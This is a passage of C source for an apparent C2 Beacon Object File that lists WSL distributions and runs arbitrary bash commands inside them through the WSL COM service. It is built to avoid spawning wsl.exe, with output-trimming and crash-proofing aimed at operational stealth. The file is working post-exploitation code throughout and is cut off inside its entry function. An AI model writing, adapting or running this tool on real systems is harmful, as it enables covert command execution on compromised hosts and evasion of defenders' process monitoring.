/* wsl.c — WSL command-execution BOF (see bofdefs.h for the full rationale,
 * provenance/attribution and honest rest-gaps).
 *
 *   wsl list                       — enumerate installed WSL distributions
 *   wsl exec <distro> <command>    — run <command> in <distro> via the COM
 *                                    service (no wsl.exe child process)
 *
 * Windows x64 only. Adapted from MayerDaniel/the-one-wsl-bof (COM interface
 * research: Biswa96/wslbridge2) for this project's freestanding COFF build:
 * C-mode (CINTERFACE) client only, debug/mock/gtest scaffolding removed,
 * OpSec-noisy prints trimmed, swscanf dependency dropped (manual version parse).
 */
#define CINTERFACE
#define WIN32_LEAN_AND_MEAN
#include <windows.h>

/* WinSock2 hand-declarations (WIN32_LEAN_AND_MEAN keeps winsock*.h out, so
 * there is no clash — we only need the handful of socket calls below). */
typedef UINT_PTR SOCKET;
#define INVALID_SOCKET ((SOCKET)(~0))
#ifndef SOCKET_ERROR
#define SOCKET_ERROR (-1)
#endif
typedef unsigned long u_long;

typedef struct WSAData {
    WORD           wVersion;
    WORD           wHighVersion;
    unsigned short iMaxSockets;
    unsigned short iMaxUdpDg;
    char          *lpVendorInfo;
    char           szDescription[257];
    char           szSystemStatus[129];
} WSADATA, *LPWSADATA;

#include "bofdefs.h"

/* Version-bucketed ILxssUserSession client interfaces (MIDL-generated interop
 * headers; client vtable only — see bofdefs.h provenance). All share one CLSID
 * and IID; only the vtable slot layout differs across WSL releases. */
#include "headers/wslserviceproxystub_2.0.0.0_2.2.4.0.h"
#include "headers/wslserviceproxystub_2.3.11.0_2.3.17.0.h"
#include "headers/wslserviceproxystub_2.3.21.0_2.3.26.0.h"
#include "headers/wslserviceproxystub_2.4.4.0_2.4.13.0.h"
#include "headers/wslserviceproxystub_2.5.1.0.h"
#include "headers/wslserviceproxystub_2.5.4.0.h"
#include "headers/wslserviceproxystub_2.5.6.0_2.5.10.0.h"
#include "headers/wslserviceproxystub_2.6.0.0_2.7.0.0.h"

unsigned __stdcall BeginStub(void *p);
LONG PvectoredExceptionHandler(EXCEPTION_POINTERS *ExceptionInfo);

/* Globals carrying the parsed args to the sacrificial thread. volatile keeps
 * the compiler from generating relocations the COFF loader cannot apply. */
volatile char    *g_command         = NULL;
volatile wchar_t *g_distributionName = NULL;
volatile char    *g_action          = NULL;

typedef struct _WSL_VERSION {
    DWORD major;
    DWORD minor;
    DWORD build;
    DWORD revision;
} WSL_VERSION;

static const GUID CLSID_LxssUserSession = {
    0xA9B7A1B9, 0x0671, 0x405C,
    { 0x95, 0xF1, 0xE0, 0x61, 0x2C, 0xB4, 0xCE, 0x7E } };

static const GUID IID_ILxssUserSession_2_0_0_0 = {
    0x38541BDC, 0xF54F, 0x4CEB,
    { 0x85, 0xD0, 0x37, 0xF0, 0xF3, 0xD2, 0x61, 0x7E } };

/* ---- Dynamic imports (resolved as DLL$Func by the COFF loader) ----------- */
DECLSPEC_IMPORT int      WINAPI WS2_32$WSAStartup(WORD, LPWSADATA);
DECLSPEC_IMPORT int      WINAPI WS2_32$WSACleanup(void);
DECLSPEC_IMPORT int      WINAPI WS2_32$ioctlsocket(SOCKET, long, u_long *);
DECLSPEC_IMPORT int      WINAPI WS2_32$recv(SOCKET, char *, int, int);
DECLSPEC_IMPORT int      WINAPI WS2_32$closesocket(SOCKET);
DECLSPEC_IMPORT HRESULT  WINAPI OLE32$CoInitializeEx(LPVOID, DWORD);
DECLSPEC_IMPORT HRESULT  WINAPI OLE32$CoInitializeSecurity(PSECURITY_DESCRIPTOR, LONG, void *, void *, DWORD, DWORD, void *, DWORD, void *);
DECLSPEC_IMPORT HRESULT  WINAPI OLE32$CoCreateInstance(REFCLSID, LPUNKNOWN, DWORD, REFIID, LPVOID *);
DECLSPEC_IMPORT void     WINAPI OLE32$CoUninitialize(void);
DECLSPEC_IMPORT void     WINAPI OLE32$CoTaskMemFree(LPVOID);
DECLSPEC_IMPORT void     WINAPI KERNEL32$Sleep(DWORD);
DECLSPEC_IMPORT DWORD    WINAPI KERNEL32$WaitForSingleObject(HANDLE, DWORD);
DECLSPEC_IMPORT BOOL     WINAPI KERNEL32$GetExitCodeProcess(HANDLE, LPDWORD);
DECLSPEC_IMPORT BOOL     WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT LPVOID   WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DECLSPEC_IMPORT BOOL     WINAPI KERNEL32$HeapFree(HANDLE, DWORD, LPVOID);
DECLSPEC_IMPORT HANDLE   WINAPI KERNEL32$GetProcessHeap(void);
DECLSPEC_IMPORT PVOID    WINAPI KERNEL32$AddVectoredExceptionHandler(ULONG, PVECTORED_EXCEPTION_HANDLER);
DECLSPEC_IMPORT ULONG    WINAPI KERNEL32$RemoveVectoredExceptionHandler(PVOID);
DECLSPEC_IMPORT BOOL     WINAPI KERNEL32$GetExitCodeThread(HANDLE, LPDWORD);
DECLSPEC_IMPORT LSTATUS  WINAPI ADVAPI32$RegOpenKeyExW(HKEY, LPCWSTR, DWORD, REGSAM, PHKEY);
DECLSPEC_IMPORT LSTATUS  WINAPI ADVAPI32$RegQueryValueExW(HKEY, LPCWSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
DECLSPEC_IMPORT LSTATUS  WINAPI ADVAPI32$RegCloseKey(HKEY);
DECLSPEC_IMPORT LSTATUS  WINAPI ADVAPI32$RegEnumKeyExW(HKEY, DWORD, LPWSTR, LPDWORD, LPDWORD, LPWSTR, LPDWORD, PFILETIME);
DECLSPEC_IMPORT int      WINAPI KERNEL32$lstrcmpW(LPCWSTR, LPCWSTR);
DECLSPEC_IMPORT int      WINAPI KERNEL32$lstrcmpiA(LPCSTR, LPCSTR);
DECLSPEC_IMPORT void     __cdecl MSVCRT$_endthreadex(unsigned);
DECLSPEC_IMPORT uintptr_t __cdecl MSVCRT$_beginthreadex(void *, unsigned, unsigned(__stdcall *)(void *), void *, unsigned, unsigned *);

#define WSAStartup                    WS2_32$WSAStartup
#define WSACleanup                    WS2_32$WSACleanup
#define ioctlsocket                   WS2_32$ioctlsocket
#define recv                          WS2_32$recv
#define closesocket                   WS2_32$closesocket
#define CoInitializeEx                OLE32$CoInitializeEx
#define CoInitializeSecurity          OLE32$CoInitializeSecurity
#define CoCreateInstance              OLE32$CoCreateInstance
#define CoUninitialize                OLE32$CoUninitialize
#define CoTaskMemFree                 OLE32$CoTaskMemFree
#define Sleep                         KERNEL32$Sleep
#define WaitForSingleObject           KERNEL32$WaitForSingleObject
#define GetExitCodeProcess            KERNEL32$GetExitCodeProcess
#define CloseHandle                   KERNEL32$CloseHandle
#define HeapAlloc                     KERNEL32$HeapAlloc
#define HeapFree                      KERNEL32$HeapFree
#define GetProcessHeap                KERNEL32$GetProcessHeap
#define AddVectoredExceptionHandler   KERNEL32$AddVectoredExceptionHandler
#define RemoveVectoredExceptionHandler KERNEL32$RemoveVectoredExceptionHandler
#define GetExitCodeThread             KERNEL32$GetExitCodeThread
#define RegOpenKeyExW                 ADVAPI32$RegOpenKeyExW
#define RegQueryValueExW              ADVAPI32$RegQueryValueExW
#define RegCloseKey                   ADVAPI32$RegCloseKey
#define RegEnumKeyExW                 ADVAPI32$RegEnumKeyExW
#define wcscmp                        KERNEL32$lstrcmpW
#define _stricmp                      KERNEL32$lstrcmpiA
#define _endthreadex                  MSVCRT$_endthreadex
#define _beginthreadex                MSVCRT$_beginthreadex

#define intFree(addr)  HeapFree(GetProcessHeap(), 0, addr)
#define intAlloc(size) HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, size)

#ifndef MAKEWORD
#define MAKEWORD(a, b) ((WORD)(((BYTE)(((DWORD_PTR)(a)) & 0xff)) | ((WORD)((BYTE)(((DWORD_PTR)(b)) & 0xff))) << 8))
#endif
#ifndef FIONBIO
#define FIONBIO 0x8004667e
#endif
#define BUFFER_SIZE 4096

/* Parse "2.5.1.0" without pulling in a CRT scanf. Returns TRUE on 4 fields. */
static BOOL ParseVersion(const WCHAR *s, WSL_VERSION *v) {
    DWORD parts[4] = { 0, 0, 0, 0 };
    int idx = 0;
    BOOL any = FALSE;
    v->major = v->minor = v->build = v->revision = 0;
    while (*s && idx < 4) {
        if (*s >= L'0' && *s <= L'9') {
            parts[idx] = parts[idx] * 10 + (DWORD)(*s - L'0');
            any = TRUE;
        } else if (*s == L'.') {
            idx++;
        } else {
            break;
        }
        s++;
    }
    if (!any) return FALSE;
    v->major = parts[0];
    v->minor = parts[1];
    v->build = parts[2];
    v->revision = parts[3];
    return TRUE;
}

static BOOL GetWSLVersion(WSL_VERSION *version) {
    HKEY  hKey;
    WCHAR versionString[64] = { 0 };
    DWORD bufferSize = sizeof(versionString);
    DWORD dataType = 0;
    LONG  result;

    result = RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                           L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Lxss\\MSI",
                           0, KEY_READ, &hKey);
    if (result != ERROR_SUCCESS) {
        BeaconPrintf(CALLBACK_ERROR, "WSL not installed (Lxss\\MSI key missing, %ld)\n", result);
        return FALSE;
    }

    result = RegQueryValueExW(hKey, L"Version", NULL, &dataType,
                              (LPBYTE)versionString, &bufferSize);
    RegCloseKey(hKey);

    if (result != ERROR_SUCCESS || dataType != REG_SZ) {
        BeaconPrintf(CALLBACK_ERROR, "Failed to read WSL version (%ld)\n", result);
        return FALSE;
    }

    if (!ParseVersion(versionString, version)) {
        BeaconPrintf(CALLBACK_ERROR, "Unparseable WSL version string: %S\n", versionString);
        return FALSE;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "WSL version: %u.%u.%u.%u\n",
                 version->major, version->minor, version->build, version->revision);
    return TRUE;
}

static int CompareVersion(WSL_VERSION *v1, DWORD maj, DWORD min, DWORD bld, DWORD rev) {
    if (v1->major != maj) return (int)v1->major - (int)maj;
    if (v1->minor != min) return (int)v1->minor - (int)min;
    if (v1->build != bld) return (int)v1->build - (int)bld;
    return (int)v1->revision - (int)rev;
}

typedef enum _WSL_INTERFACE_VERSION {
    WSL_IF_2_0_0_0,
    WSL_IF_2_3_11_0,
    WSL_IF_2_3_21_0,
    WSL_IF_2_4_4_0,
    WSL_IF_2_5_1_0,
    WSL_IF_2_5_4_0,
    WSL_IF_2_5_6_0,
    WSL_IF_2_6_0_0,
    WSL_IF_UNKNOWN
} WSL_INTERFACE_VERSION;

static WSL_INTERFACE_VERSION DetermineInterfaceVersion(WSL_VERSION *v) {
    if (CompareVersion(v, 2, 0, 0, 0) >= 0 && CompareVersion(v, 2, 2, 4, 0) <= 0)   return WSL_IF_2_0_0_0;
    if (CompareVersion(v, 2, 3, 11, 0) >= 0 && CompareVersion(v, 2, 3, 17, 0) <= 0) return WSL_IF_2_3_11_0;
    if (CompareVersion(v, 2, 3, 21, 0) >= 0 && CompareVersion(v, 2, 3, 26, 0) <= 0) return WSL_IF_2_3_21_0;
    if (CompareVersion(v, 2, 4, 4, 0) >= 0 && CompareVersion(v, 2, 4, 13, 0) <= 0)  return WSL_IF_2_4_4_0;
    if (v->major == 2 && v->minor == 5 && v->build == 1)                            return WSL_IF_2_5_1_0;
    if (v->major == 2 && v->minor == 5 && v->build == 4)                            return WSL_IF_2_5_4_0;
    if (CompareVersion(v, 2, 5, 6, 0) >= 0 && CompareVersion(v, 2, 5, 10, 0) <= 0)  return WSL_IF_2_5_6_0;
    if (CompareVersion(v, 2, 6, 0, 0) >= 0)                                         return WSL_IF_2_6_0_0;
    return WSL_IF_UNKNOWN;
}

/* `wsl list` — read the distro registry directly (no COM needed). */
static void listDistributions(void) {
    HKEY hKey;
    LONG result = RegOpenKeyExW(HKEY_CURRENT_USER,
                                L"Software\\Microsoft\\Windows\\CurrentVersion\\Lxss",
                                0, KEY_READ, &hKey);
    if (result != ERROR_SUCCESS) {
        BeaconPrintf(CALLBACK_ERROR, "No WSL distributions registered (%ld)\n", result);
        return;
    }

    DWORD index = 0;
    WCHAR subKeyName[256];
    DWORD subKeyNameLen;
    int   foundDistros = 0;
    WCHAR defaultGuid[256];
    DWORD defaultGuidLen = sizeof(defaultGuid);
    DWORD i;

    for (i = 0; i < 256; i++) { subKeyName[i] = 0; defaultGuid[i] = 0; }

    RegQueryValueExW(hKey, L"DefaultDistribution", NULL, NULL,
                     (LPBYTE)defaultGuid, &defaultGuidLen);

    BeaconPrintf(CALLBACK_OUTPUT, "WSL distributions:\n");

    while (1) {
        subKeyNameLen = sizeof(subKeyName) / sizeof(WCHAR);
        result = RegEnumKeyExW(hKey, index++, subKeyName, &subKeyNameLen,
                               NULL, NULL, NULL, NULL);
        if (result != ERROR_SUCCESS) break;

        HKEY hDistroKey;
        if (RegOpenKeyExW(hKey, subKeyName, 0, KEY_READ, &hDistroKey) != ERROR_SUCCESS)
            continue;

        WCHAR distroName[256];
        DWORD distroNameLen = sizeof(distroName);
        DWORD j;
        for (j = 0; j < 256; j++) distroName[j] = 0;

        result = RegQueryValueExW(hDistroKey, L"DistributionName", NULL, NULL,
                                  (LPBYTE)distroName, &distroNameLen);

        DWORD version = 0;
        DWORD versionLen = sizeof(version);
        RegQueryValueExW(hDistroKey, L"Version", NULL, NULL,
                         (LPBYTE)&version, &versionLen);

        if (result == ERROR_SUCCESS && distroName[0] != 0) {
            int isDefault = (wcscmp(subKeyName, defaultGuid) == 0);
            if (isDefault)
                BeaconPrintf(CALLBACK_OUTPUT, "  %S (Default) (WSL%d)\n", distroName, version);
            else
                BeaconPrintf(CALLBACK_OUTPUT, "  %S (WSL%d)\n", distroName, version);
            foundDistros = 1;
        }
        RegCloseKey(hDistroKey);
    }
    RegCloseKey(hKey);

    if (!foundDistros)
        BeaconPrintf(CALLBACK_OUTPUT, "  (none found)\n");
}

/* `wsl exec <distro> <cmd>` — resolve the distro, spawn /bin/bash -c "<cmd>"
 * through the COM service, drain stdout. Runs on the sacrificial thread. */
static void initializeCom(void) {
    HRESULT hr;
    void   *session = NULL;
    WSADATA wsaData;
    char   *buffer = NULL;
    WSL_VERSION wslVersion = { 0 };
    WSL_INTERFACE_VERSION ifVersion;

    wchar_t *distroName = (wchar_t *)g_distributionName;
    char    *command    = (char *)g_command;

    if (!GetWSLVersion(&wslVersion)) return;

    ifVersion = DetermineInterfaceVersion(&wslVersion);
    if (ifVersion == WSL_IF_UNKNOWN) {
        BeaconPrintf(CALLBACK_ERROR, "Unsupported WSL version: %u.%u.%u.%u\n",
                     wslVersion.major, wslVersion.minor, wslVersion.build, wslVersion.revision);
        return;
    }

    int wsaResult = WSAStartup(MAKEWORD(2, 2), &wsaData);
    if (wsaResult != 0) {
        BeaconPrintf(CALLBACK_ERROR, "WSAStartup failed: %d\n", wsaResult);
        return;
    }

    hr = CoInitializeEx(NULL, COINIT_MULTITHREADED);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "CoInitializeEx failed: 0x%08X\n", hr);
        WSACleanup();
        return;
    }

    hr = CoInitializeSecurity(NULL, -1, NULL, NULL,
                              RPC_C_AUTHN_LEVEL_DEFAULT,
                              RPC_C_IMP_LEVEL_IMPERSONATE,
                              NULL, EOAC_STATIC_CLOAKING, NULL);
    if (FAILED(hr) && hr != RPC_E_TOO_LATE) {
        BeaconPrintf(CALLBACK_ERROR, "CoInitializeSecurity failed: 0x%08X\n", hr);
    }

    hr = CoCreateInstance(&CLSID_LxssUserSession, NULL, CLSCTX_LOCAL_SERVER,
                          &IID_ILxssUserSession_2_0_0_0, (LPVOID *)&session);
    if (FAILED(hr)) {
        BeaconPrintf(CALLBACK_ERROR, "CoCreateInstance failed: 0x%08X (is WSL running?)\n", hr);
        CoUninitialize();
        WSACleanup();
        return;
    }

    if (session) {
        LXSS_ERROR_INFO errorInfo = { 0 };
        GUID distroGuid = { 0 };

        if (!distroName) {
            BeaconPrintf(CALLBACK_ERROR, "Missing distribution name\n");
            goto release;
        }

        /* Resolve distro name -> GUID (vtable slot differs per version). */
        if (ifVersion == WSL_IF_2_0_0_0) {
            ILxssUserSession_2_0_0_0_2_2_4_0 *s = (ILxssUserSession_2_0_0_0_2_2_4_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else if (ifVersion == WSL_IF_2_3_11_0) {
            ILxssUserSession_2_3_11_0_2_3_17_0 *s = (ILxssUserSession_2_3_11_0_2_3_17_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else if (ifVersion == WSL_IF_2_3_21_0) {
            ILxssUserSession_2_3_21_0_2_3_26_0 *s = (ILxssUserSession_2_3_21_0_2_3_26_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else if (ifVersion == WSL_IF_2_4_4_0) {
            ILxssUserSession_2_4_4_0_2_4_13_0 *s = (ILxssUserSession_2_4_4_0_2_4_13_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else if (ifVersion == WSL_IF_2_5_1_0) {
            ILxssUserSession_2_5_1_0 *s = (ILxssUserSession_2_5_1_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else if (ifVersion == WSL_IF_2_5_4_0) {
            ILxssUserSession_2_5_4_0 *s = (ILxssUserSession_2_5_4_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else if (ifVersion == WSL_IF_2_5_6_0) {
            ILxssUserSession_2_5_6_0_2_5_10_0 *s = (ILxssUserSession_2_5_6_0_2_5_10_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else if (ifVersion == WSL_IF_2_6_0_0) {
            ILxssUserSession_2_6_0_0_2_7_0_0 *s = (ILxssUserSession_2_6_0_0_2_7_0_0 *)session;
            hr = s->lpVtbl->GetDistributionId(s, distroName, 0, &errorInfo, &distroGuid);
        } else {
            hr = E_FAIL;
        }

        if (FAILED(hr)) {
            BeaconPrintf(CALLBACK_ERROR, "GetDistributionId failed: 0x%08X\n", hr);
            if (errorInfo.Member10) { BeaconPrintf(CALLBACK_ERROR, "Error: %S\n", errorInfo.Member10); CoTaskMemFree(errorInfo.Member10); }
            if (errorInfo.Member18) { CoTaskMemFree(errorInfo.Member18); }
            goto release;
        }

        const char *commandLine[4];
        commandLine[0] = "/bin/bash";
        commandLine[1] = "-c";
        commandLine[2] = command;
        commandLine[3] = NULL;

        LXSS_STD_HANDLES stdHandles = { 0 };
        stdHandles.Member0.Member0  = 0; stdHandles.Member0.Member4  = LxssHandleConsole;
        stdHandles.Member8.Member0  = 0; stdHandles.Member8.Member4  = LxssHandleConsole;
        stdHandles.Member10.Member0 = 0; stdHandles.Member10.Member4 = LxssHandleConsole;

        GUID   distributionId = { 0 };
        GUID   instanceId     = { 0 };
        HANDLE processHandle  = NULL;
        HANDLE serverHandle   = NULL;
        SOCKET stdinHandle    = 0;
        SOCKET stdoutHandle   = 0;
        SOCKET stderrHandle   = 0;
        SOCKET commChannel    = 0;
        SOCKET interopSocket  = 0;
        LXSS_ERROR_INFO createError = { 0 };

        /* CreateLxProcess: v2.0.0.0-2.2.4.0 = 23 params (no InteropSocket);
         * v2.3.11.0+ = 24 params. if-else avoids a jump table (bad relocs). */
        if (ifVersion == WSL_IF_2_0_0_0) {
            ILxssUserSession_2_0_0_0_2_2_4_0 *s = (ILxssUserSession_2_0_0_0_2_2_4_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, &createError);
        } else if (ifVersion == WSL_IF_2_3_11_0) {
            ILxssUserSession_2_3_11_0_2_3_17_0 *s = (ILxssUserSession_2_3_11_0_2_3_17_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, (HANDLE *)&interopSocket, &createError);
        } else if (ifVersion == WSL_IF_2_3_21_0) {
            ILxssUserSession_2_3_21_0_2_3_26_0 *s = (ILxssUserSession_2_3_21_0_2_3_26_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, (HANDLE *)&interopSocket, &createError);
        } else if (ifVersion == WSL_IF_2_4_4_0) {
            ILxssUserSession_2_4_4_0_2_4_13_0 *s = (ILxssUserSession_2_4_4_0_2_4_13_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, (HANDLE *)&interopSocket, &createError);
        } else if (ifVersion == WSL_IF_2_5_1_0) {
            ILxssUserSession_2_5_1_0 *s = (ILxssUserSession_2_5_1_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, (HANDLE *)&interopSocket, &createError);
        } else if (ifVersion == WSL_IF_2_5_4_0) {
            ILxssUserSession_2_5_4_0 *s = (ILxssUserSession_2_5_4_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, (HANDLE *)&interopSocket, &createError);
        } else if (ifVersion == WSL_IF_2_5_6_0) {
            ILxssUserSession_2_5_6_0_2_5_10_0 *s = (ILxssUserSession_2_5_6_0_2_5_10_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, (HANDLE *)&interopSocket, &createError);
        } else if (ifVersion == WSL_IF_2_6_0_0) {
            ILxssUserSession_2_6_0_0_2_7_0_0 *s = (ILxssUserSession_2_6_0_0_2_7_0_0 *)session;
            hr = s->lpVtbl->CreateLxProcess(s, &distroGuid, "/bin/bash", 3, commandLine,
                NULL, NULL, NULL, 0, NULL, 80, 25, 0, &stdHandles, 0,
                &distributionId, &instanceId, &processHandle, &serverHandle,
                (HANDLE *)&stdinHandle, (HANDLE *)&stdoutHandle, (HANDLE *)&stderrHandle,
                (HANDLE *)&commChannel, (HANDLE *)&interopSocket, &createError);
        } else {
            hr = E_FAIL;
        }

        if (FAILED(hr)) {
            BeaconPrintf(CALLBACK_ERROR, "CreateLxProcess failed: 0x%08X\n", hr);
            if (createError.Member10) { BeaconPrintf(CALLBACK_ERROR, "Error: %S\n", createError.Member10); CoTaskMemFree(createError.Member10); }
            if (createError.Member18) { BeaconPrintf(CALLBACK_ERROR, "Warn: %S\n", createError.Member18); CoTaskMemFree(createError.Member18); }
        } else {
            buffer = (char *)intAlloc(BUFFER_SIZE);
            if (!buffer) {
                BeaconPrintf(CALLBACK_ERROR, "Buffer alloc failed\n");
                goto cleanup;
            }

            if (stdoutHandle) {
                u_long mode = 1;
                ioctlsocket((SOCKET)(ULONG_PTR)stdoutHandle, FIONBIO, &mode);
                Sleep(2000); /* let the process produce output (rest-gap: one-shot) */

                int bytesRead = 0;
                int totalBytes = 0;
                while ((bytesRead = recv((SOCKET)(ULONG_PTR)stdoutHandle, buffer, BUFFER_SIZE - 1, 0)) > 0) {
                    buffer[bytesRead] = '\0';
                    totalBytes += bytesRead;
                    BeaconPrintf(CALLBACK_OUTPUT, "%s", buffer);
                }
                if (totalBytes == 0)
                    BeaconPrintf(CALLBACK_OUTPUT, "(no output)\n");
            }

            if (processHandle) {
                DWORD waitResult = WaitForSingleObject(processHandle, 10000);
                if (waitResult == WAIT_OBJECT_0) {
                    DWORD exitCode = 0;
                    if (GetExitCodeProcess(processHandle, &exitCode))
                        BeaconPrintf(CALLBACK_OUTPUT, "\n[exit %d]\n", exitCode);
                } else if (waitResult == WAIT_TIMEOUT) {
                    BeaconPrintf(CALLBACK_OUTPUT, "\n[still running after timeout]\n");
                }
            }

        cleanup:
            if (buffer) { intFree(buffer); buffer = NULL; }
            if (processHandle) CloseHandle(processHandle);
            if (serverHandle)  CloseHandle(serverHandle);
            if (stdinHandle)   closesocket(stdinHandle);
            if (stdoutHandle)  closesocket(stdoutHandle);
            if (stderrHandle)  closesocket(stderrHandle);
            if (commChannel)   closesocket(commChannel);
            if (interopSocket) closesocket(interopSocket);
        }

    release:
        if (ifVersion == WSL_IF_2_0_0_0)
            ((ILxssUserSession_2_0_0_0_2_2_4_0 *)session)->lpVtbl->Release((ILxssUserSession_2_0_0_0_2_2_4_0 *)session);
        else if (ifVersion == WSL_IF_2_3_11_0)
            ((ILxssUserSession_2_3_11_0_2_3_17_0 *)session)->lpVtbl->Release((ILxssUserSession_2_3_11_0_2_3_17_0 *)session);
        else if (ifVersion == WSL_IF_2_3_21_0)
            ((ILxssUserSession_2_3_21_0_2_3_26_0 *)session)->lpVtbl->Release((ILxssUserSession_2_3_21_0_2_3_26_0 *)session);
        else if (ifVersion == WSL_IF_2_4_4_0)
            ((ILxssUserSession_2_4_4_0_2_4_13_0 *)session)->lpVtbl->Release((ILxssUserSession_2_4_4_0_2_4_13_0 *)session);
        else if (ifVersion == WSL_IF_2_5_1_0)
            ((ILxssUserSession_2_5_1_0 *)session)->lpVtbl->Release((ILxssUserSession_2_5_1_0 *)session);
        else if (ifVersion == WSL_IF_2_5_4_0)
            ((ILxssUserSession_2_5_4_0 *)session)->lpVtbl->Release((ILxssUserSession_2_5_4_0 *)session);
        else if (ifVersion == WSL_IF_2_5_6_0)
            ((ILxssUserSession_2_5_6_0_2_5_10_0 *)session)->lpVtbl->Release((ILxssUserSession_2_5_6_0_2_5_10_0 *)session);
        else if (ifVersion == WSL_IF_2_6_0_0)
            ((ILxssUserSession_2_6_0_0_2_7_0_0 *)session)->lpVtbl->Release((ILxssUserSession_2_6_0_0_2_7_0_0 *)session);
    }

    CoUninitialize();
    WSACleanup();
}

void go(char *args, int len) {
    datap  parser = { 0 };
    DWORD  exitcode = 0;
    HANDLE thread = NULL;
    char  *action = NULL;
    char  *cmd = NULL;
    wchar_t *distro = NULL;

    BeaconDataParse(&parser, args, len);
    action = (char *)BeaconDataExtract(&parser, NULL);

    if (action == NULL || action[0] == 0) {
        BeaconPrintf(CALLBACK_OUTPUT,
            "WSL BOF — run commands in a WSL2 distro via COM (no wsl.exe)\n"
            "  wsl list\n"
            "  wsl exec <distro> <command>\n");
        return;
    }

    g_action = action;

    /* Local char arrays for the action compare — avoids ADDR64 relocations on
     * string literals that the COFF loader would have to fix up. */
    char listStr[5]; char execStr[5];
    listStr[0]='l'; listStr[1]='i'; listStr[2]='s'; listStr[3]='t'; listStr[4]=0;
    execStr[0]='e'; execStr[1]='x'; execStr[2]='e'; execStr[3]='c'; execStr[4]=0;

    if (_stricmp(action, listStr) == 0) {
        wchar_t *nullDistro = 0; char *nullCmd = 0;
        g_distributionName = nullDistro;
        g_command = nullCmd;
    } else if (_stricmp(action, execStr) == 0) {
        distro = (wchar_t *)BeaconDataExtract(&parser, NULL);
        cmd    = (char *)BeaconDataExtract(&parser, NULL);
        if (distro == NULL || distro[0] == 0) {
            BeaconPrintf(CALLBACK_ERROR, "Missing distribution name — usage: wsl exec <distro> <command>\n");
            return;
        }
        if (cmd == NULL || cmd[0] == 0) {
            BeaconPrintf(CALLBACK_ERROR, "Missing command — usage: wsl exec <distro> <command>\n");
            return;
        }
        g_command = cmd;
        g_distributionName = distro;
    } else {
        BeaconPrintf(CALLBACK_ERROR, "Unknown action '%s' — use 'list' or 'exec'\n", action);
        return;
    }

    /* RPC raises errors via SEH. The COFF environment has no SEH, so run the
     * COM/registry work on a sacrificial thread guarded by a VEH that turns an
     * unhandled RPC exception into a non-zero thread exit code (no beacon crash).
     * The caller thread blocks until the worker finishes. */
    AddVectoredExceptionHandler(0, (PVECTORED_EXCEPTION_HANDLER)PvectoredExceptionHandler);
    thread = (HANDLE)_beginthreadex(NULL, 0, BeginStub, NULL, 0, NULL);
    if (!thread) {
        BeaconPrintf(CALLBACK_ERROR, "Failed to start worker thread\n");
        return;
    }
    WaitForSingleObject(thread, INFINITE);
    GetExitCodeThread(thread, &exitcode);
    if (exitcode != 0)
        BeaconPrintf(CALLBACK_ERROR, "Exception while running: 0x%x\n", exitcode);
